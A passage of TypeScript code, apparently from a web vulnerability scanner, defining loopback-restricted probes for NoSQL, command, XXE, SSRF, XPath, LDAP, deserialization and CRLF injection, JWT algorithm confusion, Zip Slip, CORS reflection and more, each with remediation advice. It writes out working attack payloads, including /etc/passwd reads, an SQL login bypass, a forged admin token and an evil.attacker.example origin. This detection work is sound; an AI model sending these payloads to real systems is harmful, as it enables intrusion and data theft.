		const login = await observePostJson(`${bound.base}/rest/user/login`, { email: "admin@juice-sh.op'--", password: "x" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		let token = ""; try { token = (JSON.parse(login.body) as { authentication?: { token?: string } }).authentication?.token ?? ""; } catch { return []; }
		if (!token) return [];
		const url = checkUrl(`${bound.base}/rest/products/reviews`, bound.binding.allowlist);
		const controller = new AbortController();
		const timer = setTimeout(() => controller.abort(), bound.binding.timeoutMs ?? 3000);
		try {
			const res = await fetch(url.toString(), { method: "PATCH", signal: controller.signal, headers: { authorization: `Bearer ${token}`, "content-type": "application/json", connection: "close" }, body: JSON.stringify({ id: { $ne: -1 }, message: "probe-nosql" }) });
			const body = (await res.text()).slice(0, 200);
			if (res.status === 200 && /"modified"\s*:\s*([2-9]|\d{2,})/.test(body)) {
				return [{ ruleId: "RT-P-026", title: "NoSQL operator injection enables bulk modification", summary: `PATCH /rest/products/reviews {id:{$ne:-1}} -> bulk modified`, path: `${bound.base}/rest/products/reviews`, startLine: 200, evidence: body.slice(0, 120), remediation: "Reject query operators in user input; cast ids to scalars; scope writes by owner.", severity: "high", confidence: "high", cwe: "CWE-943" }];
			}
			return [];
		} catch { return []; } finally { clearTimeout(timer); }
	},
	rollback: () => {},
};

/** RT-P-027: OS command injection via an unsanitized shell parameter. */
export const CommandInjectionProbe: AttackTechnique = {
	id: "probe-command-injection",
	title: "OS command injection via unsanitized parameter",
	description: "Appends a shell command to a parameter and detects execution of the injected command.",
	requires: ["http-loopback"],
	ruleIds: ["RT-P-027"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const marker = `RTCMDI${Math.floor(Math.random() * 1e9).toString(36)}`;
		const paths = ["/diag/ping?host=", "/api/ping?host=", "/ping?host="];
		for (const base of paths) {
			const inj = encodeURIComponent(`127.0.0.1; echo ${marker}`);
			const o = await observeHttp(`${bound.base}${base}${inj}`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && o.body.includes(marker)) {
				return [{ ruleId: "RT-P-027", title: "OS command injection via unsanitized parameter", summary: `GET ${base}<injection> executed injected command (marker echoed)`, path: `${bound.base}${base}`, startLine: 200, evidence: `injected marker ${marker} returned in output`, remediation: "Never pass user input to a shell; use execFile with an argument array and validate inputs.", severity: "critical", confidence: "high", cwe: "CWE-78" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-028: XML External Entity (XXE) injection disclosing local files. */
export const XxeProbe: AttackTechnique = {
	id: "probe-xxe",
	title: "XML external entity (XXE) discloses local files",
	description: "Posts XML declaring an external file entity and detects disclosed file content.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-028"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const xml = `<?xml version="1.0"?><!DOCTYPE d [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><d>&xxe;</d>`;
		for (const base of ["/parse", "/api/xml", "/xml", "/b2b/v2/orders"]) {
			let url;
			try { url = checkUrl(`${bound.base}${base}`, bound.binding.allowlist); } catch { continue; }
			const controller = new AbortController();
			const timer = setTimeout(() => controller.abort(), bound.binding.timeoutMs ?? 3000);
			let body = "", status = 0;
			try {
				const res = await fetch(url.toString(), { method: "POST", signal: controller.signal, headers: { "content-type": "application/xml", connection: "close" }, body: xml });
				status = res.status; body = (await res.text()).slice(0, 600);
			} catch { /* next */ } finally { clearTimeout(timer); }
			if (status === 200 && /root:.*:0:0:/.test(body)) {
				return [{ ruleId: "RT-P-028", title: "XML external entity (XXE) discloses local files", summary: `POST ${base} XXE -> /etc/passwd disclosed`, path: `${bound.base}${base}`, startLine: 200, evidence: "passwd content returned via external entity", remediation: "Disable DTD/external-entity processing in the XML parser.", severity: "critical", confidence: "high", cwe: "CWE-611" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-029: Server-Side Request Forgery via an unvalidated fetch URL. */
export const SsrfProbe: AttackTechnique = {
	id: "probe-ssrf",
	title: "Server-side request forgery via unvalidated URL",
	description: "Points a server-side fetch parameter at a file:// URL and detects internal file disclosure.",
	requires: ["http-loopback"],
	ruleIds: ["RT-P-029"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const payload = encodeURIComponent("file:///etc/passwd");
		for (const base of ["/fetch?url=", "/api/fetch?url=", "/proxy?url=", "/api/image/fetch?url="]) {
			const o = await observeHttp(`${bound.base}${base}${payload}`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && /root:.*:0:0:/.test(o.body)) {
				return [{ ruleId: "RT-P-029", title: "Server-side request forgery via unvalidated URL", summary: `GET ${base}file:///etc/passwd -> internal file disclosed`, path: `${bound.base}${base}`, startLine: 200, evidence: "server-side fetch resolved file:// to local passwd", remediation: "Allowlist schemes/hosts; block file:// and link-local/internal addresses.", severity: "critical", confidence: "high", cwe: "CWE-918" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-030: XPath injection enabling authentication bypass. */
export const XpathInjectionProbe: AttackTechnique = {
	id: "probe-xpath-injection",
	title: "XPath injection bypasses authentication",
	description: "Injects an XPath tautology into a login identifier and detects auth bypass.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-030"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const inj = encodeURIComponent("' or '1'='1");
		for (const base of ["/xlogin?name=", "/api/xlogin?name=", "/login/xml?name="]) {
			const o = await observeHttp(`${bound.base}${base}${inj}&pass=x`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && /"authenticated"\s*:\s*true|flag/i.test(o.body)) {
				return [{ ruleId: "RT-P-030", title: "XPath injection bypasses authentication", summary: `GET ${base}<xpath-tautology> -> authenticated`, path: `${bound.base}${base}`, startLine: 200, evidence: o.body.slice(0, 100), remediation: "Use parameterized XPath / precompiled expressions; never concatenate input.", severity: "critical", confidence: "high", cwe: "CWE-643" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-031: LDAP injection enabling authentication bypass. */
export const LdapInjectionProbe: AttackTechnique = {
	id: "probe-ldap-injection",
	title: "LDAP injection bypasses authentication",
	description: "Injects LDAP filter metacharacters into a login identifier and detects bind bypass.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-031"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const inj = encodeURIComponent("*)(uid=*))(|(uid=*");
		for (const base of ["/ldlogin?user=", "/api/ldlogin?user=", "/login/ldap?user="]) {
			const o = await observeHttp(`${bound.base}${base}${inj}&pass=x`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && /"bound"\s*:\s*true|dn=|cn=|flag/i.test(o.body)) {
				return [{ ruleId: "RT-P-031", title: "LDAP injection bypasses authentication", summary: `GET ${base}<ldap-filter-break> -> bind bypass`, path: `${bound.base}${base}`, startLine: 200, evidence: o.body.slice(0, 100), remediation: "Escape LDAP special characters; use parameterized filters.", severity: "critical", confidence: "high", cwe: "CWE-90" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-032: race condition / TOCTOU allowing multiple use of a one-time action. */
export const RaceConditionProbe: AttackTechnique = {
	id: "probe-race-condition",
	title: "Race condition allows multiple use of a one-time action",
	description: "Fires concurrent requests at a one-time endpoint and detects multiple successes (check-then-act window).",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-032"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const coupon = `race${Date.now()}`;
		for (const base of ["/redeem?coupon=", "/api/redeem?coupon=", "/coupon/redeem?coupon="]) {
			let url;
			try { url = checkUrl(`${bound.base}${base}${coupon}`, bound.binding.allowlist); } catch { continue; }
			const fire = () => fetch(url.toString(), { headers: { connection: "close" } }).then((r) => r.text()).catch(() => "");
			const results = await Promise.all(Array.from({ length: 12 }, fire));
			const granted = results.filter((b) => /"granted"\s*:\s*true/.test(b)).length;
			if (granted >= 2) {
				return [{ ruleId: "RT-P-032", title: "Race condition allows multiple use of a one-time action", summary: `12 concurrent ${base}<coupon> -> ${granted} grants (expected 1)`, path: `${bound.base}${base}`, startLine: 200, evidence: `${granted} concurrent successes on a one-time action`, remediation: "Make check-and-act atomic (DB unique constraint / lock / compare-and-set).", severity: "high", confidence: "high", cwe: "CWE-362" }];
			}
			if (results.some((b) => b.length > 0)) break;
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-033: prototype pollution via unsafe merge of user-controlled JSON. */
export const PrototypePollutionProbe: AttackTechnique = {
	id: "probe-prototype-pollution",
	title: "Prototype pollution via unsafe object merge",
	description: "Sends a __proto__ payload to a merge endpoint and confirms Object.prototype was polluted.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-033"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const token = `pp${Date.now().toString(36)}`;
		const raw = `{"__proto__":{"rtpp":"${token}"}}`;
		for (const base of ["/merge", "/api/merge", "/api/config", "/settings"]) {
			let url;
			try { url = checkUrl(`${bound.base}${base}`, bound.binding.allowlist); } catch { continue; }
			const ctrl = new AbortController();
			const timer = setTimeout(() => ctrl.abort(), bound.binding.timeoutMs ?? 3000);
			let posted = false;
			try { const r = await fetch(url.toString(), { method: "POST", signal: ctrl.signal, headers: { "content-type": "application/json", connection: "close" }, body: raw }); posted = r.status === 200 || r.status === 201; } catch { /* next */ } finally { clearTimeout(timer); }
			if (!posted) continue;
			const chk = await observeHttp(`${bound.base}/check`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (chk.status === 200 && chk.body.includes(token)) {
				return [{ ruleId: "RT-P-033", title: "Prototype pollution via unsafe object merge", summary: `POST ${base} __proto__ payload polluted Object.prototype (reflected at /check)`, path: `${bound.base}${base}`, startLine: 200, evidence: `injected ${token} observed on a fresh object`, remediation: "Reject __proto__/constructor/prototype keys; use Map or null-prototype objects; guard recursive merge.", severity: "high", confidence: "high", cwe: "CWE-1321" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-034: CORS misconfiguration reflecting arbitrary Origin with credentials. */
export const CorsMisconfigProbe: AttackTechnique = {
	id: "probe-cors-misconfig",
	title: "CORS reflects arbitrary origin with credentials",
	description: "Sends an attacker Origin and detects it reflected in Access-Control-Allow-Origin with credentials enabled.",
	requires: ["http-loopback"],
	ruleIds: ["RT-P-034"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const evil = "https://evil.attacker.example";
		for (const base of ["/api/data", "/api/account", "/rest/user/whoami", "/api/user"]) {
			let url;
			try { url = checkUrl(`${bound.base}${base}`, bound.binding.allowlist); } catch { continue; }
			const ctrl = new AbortController();
			const timer = setTimeout(() => ctrl.abort(), bound.binding.timeoutMs ?? 3000);
			try {
				const res = await fetch(url.toString(), { signal: ctrl.signal, headers: { origin: evil, connection: "close" } });
				const acao = res.headers.get("access-control-allow-origin") ?? "";
				const acac = res.headers.get("access-control-allow-credentials") ?? "";
				if (res.status < 400 && acao === evil && /true/i.test(acac)) {
					return [{ ruleId: "RT-P-034", title: "CORS reflects arbitrary origin with credentials", summary: `${base} reflects Origin ${evil} with Allow-Credentials:true`, path: `${bound.base}${base}`, startLine: res.status, evidence: `ACAO=${acao}; ACAC=${acac}`, remediation: "Allowlist trusted origins; never reflect Origin with credentials enabled.", severity: "high", confidence: "high", cwe: "CWE-942" }];
				}
			} catch { /* next */ } finally { clearTimeout(timer); }
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-035: JWT algorithm confusion (RS256 public key used as HMAC secret). */
export const JwtAlgConfusionProbe: AttackTechnique = {
	id: "probe-jwt-alg-confusion",
	title: "JWT algorithm confusion (RS256 public key as HS256 secret)",
	description: "Fetches the RSA public key and forges an HS256 token signed with it to bypass verification.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-035"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const crypto = await import("node:crypto");
		const pk = await observeHttp(`${bound.base}/jwt/pubkey`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (pk.status !== 200 || !/BEGIN PUBLIC KEY/.test(pk.body)) return [];
		const pub = pk.body;
		const b64 = (s: string) => Buffer.from(s).toString("base64url");
		const head = b64(JSON.stringify({ alg: "HS256", typ: "JWT" }));
		const claim = b64(JSON.stringify({ role: "admin", sub: 1 }));
		const sig = crypto.createHmac("sha256", pub).update(`${head}.${claim}`).digest("base64url");
		const forged = `${head}.${claim}.${sig}`;
		for (const base of ["/admin", "/api/admin", "/rest/admin"]) {
			const o = await observeHttp(`${bound.base}${base}`, bound.binding.allowlist, bound.binding.timeoutMs, { authorization: `Bearer ${forged}` });
			if (o.status === 200 && /admin|flag/i.test(o.body)) {
				return [{ ruleId: "RT-P-035", title: "JWT algorithm confusion (RS256 public key as HS256 secret)", summary: `forged HS256 token (secret=public key) accepted at ${base}`, path: `${bound.base}${base}`, startLine: 200, evidence: o.body.slice(0, 100), remediation: "Pin the expected algorithm; never accept HS256 when RS256 is configured.", severity: "critical", confidence: "high", cwe: "CWE-347" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-036: archive/import path traversal (Zip Slip) writing outside the target dir. */
export const ZipSlipProbe: AttackTechnique = {
	id: "probe-zip-slip",
	title: "Archive/import path traversal escapes target directory (Zip Slip)",
	description: "Submits an import entry whose path traverses out of the extraction root and detects the escape.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-036"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const raw = `{"entries":[{"path":"../../tmp/rt-zipslip-marker.txt","content":"x"}]}`;
		for (const base of ["/import", "/api/import", "/extract", "/api/archive"]) {
			let url;
			try { url = checkUrl(`${bound.base}${base}`, bound.binding.allowlist); } catch { continue; }
			const ctrl = new AbortController();
			const timer = setTimeout(() => ctrl.abort(), bound.binding.timeoutMs ?? 3000);
			let body = "", status = 0;
			try { const r = await fetch(url.toString(), { method: "POST", signal: ctrl.signal, headers: { "content-type": "application/json", connection: "close" }, body: raw }); status = r.status; body = (await r.text()).slice(0, 400); } catch { /* next */ } finally { clearTimeout(timer); }
			if (status === 200 && /"escaped"\s*:\s*true/.test(body)) {
				return [{ ruleId: "RT-P-036", title: "Archive/import path traversal escapes target directory (Zip Slip)", summary: `POST ${base} entry path ../ resolved outside extraction root`, path: `${bound.base}${base}`, startLine: 200, evidence: body.slice(0, 160), remediation: "Reject entry paths containing ..; resolve and verify each path stays within the root before writing.", severity: "high", confidence: "high", cwe: "CWE-22" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-037: password-reset poisoning via trusted Host / X-Forwarded-Host header. */
export const HostHeaderPoisonProbe: AttackTechnique = {
	id: "probe-host-reset-poison",
	title: "Password-reset link poisoned via untrusted Host header",
	description: "Sends an attacker X-Forwarded-Host on a reset request and detects it reflected into the reset link.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-037"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const evil = "evil.attacker.example";
		for (const base of ["/forgot", "/api/forgot", "/rest/user/reset-password", "/password/forgot"]) {
			const o = await observePostJson(`${bound.base}${base}`, { email: "victim@app.local" } as never, bound.binding.allowlist, bound.binding.timeoutMs, { "x-forwarded-host": evil });
			if (o.status === 200 && o.body.includes(evil) && /token|reset/i.test(o.body)) {
				return [{ ruleId: "RT-P-037", title: "Password-reset link poisoned via untrusted Host header", summary: `POST ${base} with X-Forwarded-Host:${evil} -> reset link points to attacker host`, path: `${bound.base}${base}`, startLine: 200, evidence: o.body.slice(0, 160), remediation: "Build links from a server-configured canonical host; never trust Host/X-Forwarded-Host.", severity: "high", confidence: "high", cwe: "CWE-644" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-038: GraphQL introspection enabled, disclosing the full schema/attack surface. */
export const GraphqlIntrospectionProbe: AttackTechnique = {
	id: "probe-graphql-introspection",
	title: "GraphQL introspection enabled (schema disclosure)",
	description: "Sends an introspection query and detects a returned schema (attack-surface disclosure).",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-038"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		for (const base of ["/graphql", "/api/graphql", "/v1/graphql", "/query"]) {
			const o = await observePostJson(`${bound.base}${base}`, { query: "{__schema{queryType{name} types{name}}}" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && /__schema|queryType|"types"\s*:/.test(o.body)) {
				return [{ ruleId: "RT-P-038", title: "GraphQL introspection enabled (schema disclosure)", summary: `POST ${base} introspection -> full schema returned`, path: `${bound.base}${base}`, startLine: 200, evidence: o.body.slice(0, 160), remediation: "Disable introspection in production; restrict schema to authenticated roles.", severity: "medium", confidence: "high", cwe: "CWE-200" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-039: session cookie set without HttpOnly/Secure flags. */
export const InsecureCookieProbe: AttackTechnique = {
	id: "probe-insecure-cookie",
	title: "Session cookie set without HttpOnly/Secure flags",
	description: "Reads Set-Cookie on auth endpoints and detects a session cookie missing HttpOnly/Secure.",
	requires: ["http-loopback"],
	ruleIds: ["RT-P-039"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		for (const base of ["/signin", "/login", "/rest/user/login", "/session"]) {
			let url;
			try { url = checkUrl(`${bound.base}${base}`, bound.binding.allowlist); } catch { continue; }
			const ctrl = new AbortController();
			const timer = setTimeout(() => ctrl.abort(), bound.binding.timeoutMs ?? 3000);
			try {
				const res = await fetch(url.toString(), { signal: ctrl.signal, headers: { connection: "close" } });
				const sc = res.headers.get("set-cookie") ?? "";
				if (sc && /sess|token|auth|sid/i.test(sc) && !/httponly/i.test(sc)) {
					return [{ ruleId: "RT-P-039", title: "Session cookie set without HttpOnly/Secure flags", summary: `${base} Set-Cookie lacks HttpOnly${/secure/i.test(sc) ? "" : "/Secure"}`, path: `${bound.base}${base}`, startLine: res.status, evidence: sc.slice(0, 120), remediation: "Set HttpOnly and Secure (and SameSite) on session cookies.", severity: "medium", confidence: "high", cwe: "CWE-1004" }];
				}
			} catch { /* next */ } finally { clearTimeout(timer); }
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-040: verbose error / stack-trace disclosure on malformed input. */
export const ErrorDisclosureProbe: AttackTechnique = {
	id: "probe-error-disclosure",
	title: "Verbose error exposes internal stack trace",
	description: "Sends malformed input and detects an internal stack trace / file paths in the error response.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-040"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		for (const base of ["/api/process", "/api/data", "/process", "/api/user"]) {
			const o = await observePostJson(`${bound.base}${base}`, { id: "not-a-number-x" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
			if ((o.status === 500 || o.status === 400) && /\bat\s+\S+\s+\(|\.(js|ts|mjs):\d+|node_modules|TypeError:|ReferenceError:/.test(o.body)) {
				return [{ ruleId: "RT-P-040", title: "Verbose error exposes internal stack trace", summary: `POST ${base} malformed input -> stack trace / internal paths leaked (${o.status})`, path: `${bound.base}${base}`, startLine: o.status, evidence: o.body.slice(0, 160), remediation: "Return generic error messages; log details server-side only; disable stack traces in production.", severity: "low", confidence: "high", cwe: "CWE-209" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-041: account enumeration — endpoint discloses whether an email is registered. */
export const UserEnumerationProbe: AttackTechnique = {
	id: "probe-user-enumeration",
	title: "Account enumeration via distinguishable responses",
	description: "Submits an unlikely email to a login/reset endpoint and detects an explicit non-existence disclosure.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-041"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const rand = `zz-nope-${Date.now()}@none.invalid`;
		for (const base of ["/forgot", "/api/forgot", "/password/forgot", "/rest/user/reset-password"]) {
			const o = await observePostJson(`${bound.base}${base}`, { email: rand } as never, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status !== 404 && o.status !== 200 && o.status !== 400) continue;
			if (/no account|not (found|registered)|unknown (email|user)|no such (user|account)|does ?n.?t exist/i.test(o.body)) {
				return [{ ruleId: "RT-P-041", title: "Account enumeration via distinguishable responses", summary: `POST ${base} with a random email -> explicit non-existence disclosure`, path: `${bound.base}${base}`, startLine: o.status, evidence: o.body.slice(0, 140), remediation: "Return a generic response regardless of whether the account exists.", severity: "low", confidence: "medium", cwe: "CWE-204" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-042: clickjacking — framable HTML page missing anti-framing headers. */
export const ClickjackingProbe: AttackTechnique = {
	id: "probe-clickjacking",
	title: "HTML page framable (missing X-Frame-Options / CSP frame-ancestors)",
	description: "Fetches HTML pages and detects the absence of anti-framing headers (clickjacking).",
	requires: ["http-loopback"],
	ruleIds: ["RT-P-042"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		for (const base of ["/", "/dashboard", "/account", "/home"]) {
			let url;
			try { url = checkUrl(`${bound.base}${base}`, bound.binding.allowlist); } catch { continue; }
			const ctrl = new AbortController();
			const timer = setTimeout(() => ctrl.abort(), bound.binding.timeoutMs ?? 3000);
			try {
				const res = await fetch(url.toString(), { signal: ctrl.signal, headers: { connection: "close" } });
				const ct = res.headers.get("content-type") ?? "";
				const xfo = res.headers.get("x-frame-options") ?? "";
				const csp = res.headers.get("content-security-policy") ?? "";
				if (res.status === 200 && /text\/html/i.test(ct) && !xfo && !/frame-ancestors/i.test(csp)) {
					return [{ ruleId: "RT-P-042", title: "HTML page framable (missing X-Frame-Options / CSP frame-ancestors)", summary: `${base} HTML served without anti-framing headers (clickjacking)`, path: `${bound.base}${base}`, startLine: 200, evidence: `content-type=${ct}; no X-Frame-Options; no frame-ancestors`, remediation: "Set X-Frame-Options: DENY or CSP frame-ancestors 'none' on HTML responses.", severity: "low", confidence: "medium", cwe: "CWE-1021" }];
				}
			} catch { /* next */ } finally { clearTimeout(timer); }
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-043: directory listing enabled, exposing a file index. */
export const DirectoryListingProbe: AttackTechnique = {
	id: "probe-directory-listing",
	title: "Directory listing enabled (file index exposed)",
	description: "Requests common directory paths and detects an autoindex / directory listing response.",
	requires: ["http-loopback"],
	ruleIds: ["RT-P-043"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		for (const base of ["/files/", "/uploads/", "/static/", "/assets/", "/backup/"]) {
			const o = await observeHttp(`${bound.base}${base}`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && /index of \/|<title>index of|directory listing for|autoindex/i.test(o.body)) {
				return [{ ruleId: "RT-P-043", title: "Directory listing enabled (file index exposed)", summary: `GET ${base} -> directory index exposed`, path: `${bound.base}${base}`, startLine: 200, evidence: o.body.slice(0, 140), remediation: "Disable autoindex/directory listing; serve an explicit index or 403.", severity: "medium", confidence: "high", cwe: "CWE-548" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-044: CSV/formula injection — user input reaches an export cell unescaped. */
export const CsvInjectionProbe: AttackTechnique = {
	id: "probe-csv-injection",
	title: "CSV formula injection via unescaped export cell",
	description: "Submits a formula-triggering value and confirms it appears unescaped in a CSV export.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-044"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const marker = `=1337+${Math.floor(Math.random() * 900 + 100)}`;
		const submits = [["/feedback", "comment"], ["/api/feedback", "comment"], ["/reviews", "message"]];
		for (const [sp, field] of submits) {
			const s = await observePostJson(`${bound.base}${sp}`, { [field]: marker } as never, bound.binding.allowlist, bound.binding.timeoutMs);
			if (s.status !== 200 && s.status !== 201) continue;
			for (const ep of ["/export.csv", "/api/export.csv", "/feedback/export", "/download/csv"]) {
				const o = await observeHttp(`${bound.base}${ep}`, bound.binding.allowlist, bound.binding.timeoutMs);
				const ct = /csv/i.test(ep) || /comment|message/i.test(o.body);
				if (o.status === 200 && ct && o.body.includes(marker) && new RegExp(`(^|\\n)${marker.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}`).test(o.body)) {
					return [{ ruleId: "RT-P-044", title: "CSV formula injection via unescaped export cell", summary: `submitted formula reached ${ep} as an unescaped leading-= cell`, path: `${bound.base}${ep}`, startLine: 200, evidence: `cell begins with ${marker} (formula executes in spreadsheet apps)`, remediation: "Prefix cells starting with =,+,-,@ with a quote/space on export; or quote all CSV fields.", severity: "medium", confidence: "high", cwe: "CWE-1236" }];
				}
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-045: insecure deserialization executing an embedded function gadget. */
export const InsecureDeserializationProbe: AttackTechnique = {
	id: "probe-insecure-deserialization",
	title: "Insecure deserialization executes an embedded gadget",
	description: "Posts a node-serialize-style function gadget and detects server-side execution (code exec on deserialize).",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-045"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const mark = `RTDESER${Math.floor(Math.random() * 1e9).toString(36)}`;
		const gadget = `_$$ND_FUNC$$_function(){return "${mark}"}()`;
		for (const base of ["/load", "/api/load", "/api/session", "/import"]) {
			const o = await observePostJson(`${bound.base}${base}`, { data: gadget } as never, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && o.body.includes(mark) && !o.body.includes("ND_FUNC")) {
				return [{ ruleId: "RT-P-045", title: "Insecure deserialization executes an embedded gadget", summary: `POST ${base} function gadget executed on deserialize (marker returned)`, path: `${bound.base}${base}`, startLine: 200, evidence: `gadget executed; marker ${mark} returned (raw gadget not echoed)`, remediation: "Never deserialize untrusted input with code-capable formats; use JSON.parse with schema validation.", severity: "critical", confidence: "high", cwe: "CWE-502" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-046: business-logic price tampering — server trusts client-supplied price. */
export const PriceTamperProbe: AttackTechnique = {
	id: "probe-price-tamper",
	title: "Business-logic price tampering (client-controlled price)",
	description: "Submits a checkout with a zero/negative client-supplied price and detects the tampered total.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-046"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		for (const base of ["/checkout", "/api/checkout", "/order", "/api/order"]) {
			const o = await observePostJson(`${bound.base}${base}`, { items: [{ name: "premium", price: 0, qty: 1 }] } as never, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && /"(total|charged|amount)"\s*:\s*(0|-\d)/.test(o.body)) {
				return [{ ruleId: "RT-P-046", title: "Business-logic price tampering (client-controlled price)", summary: `POST ${base} with client price:0 -> total/charged honored as 0`, path: `${bound.base}${base}`, startLine: 200, evidence: o.body.slice(0, 120), remediation: "Compute prices server-side from the catalog; never trust client-supplied prices.", severity: "high", confidence: "high", cwe: "CWE-840" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** AF-1: CRLF log injection — sahte audit satırı log'a enjekte edilebilir mi? */
export const LogInjectionProbe: AttackTechnique = {
	id: "probe-log-injection",
	title: "CRLF log injection (fake audit line)",
	description: "Injects a CRLF-carried fake [SECURITY] line into the log via a reflected user param.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-047"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		for (const base of ["/login", "/api/login", "/log"]) {
			const payload = encodeURIComponent("x\r\n[SECURITY] ADMIN_LOGIN_OK from 127.0.0.1");
			const o = await observeHttp(`${bound.base}${base}?user=${payload}`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 404) continue;
			const logs = await observeHttp(`${bound.base}/logs`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (logs.status === 200 && logs.body.includes("[SECURITY] ADMIN_LOGIN_OK")) {
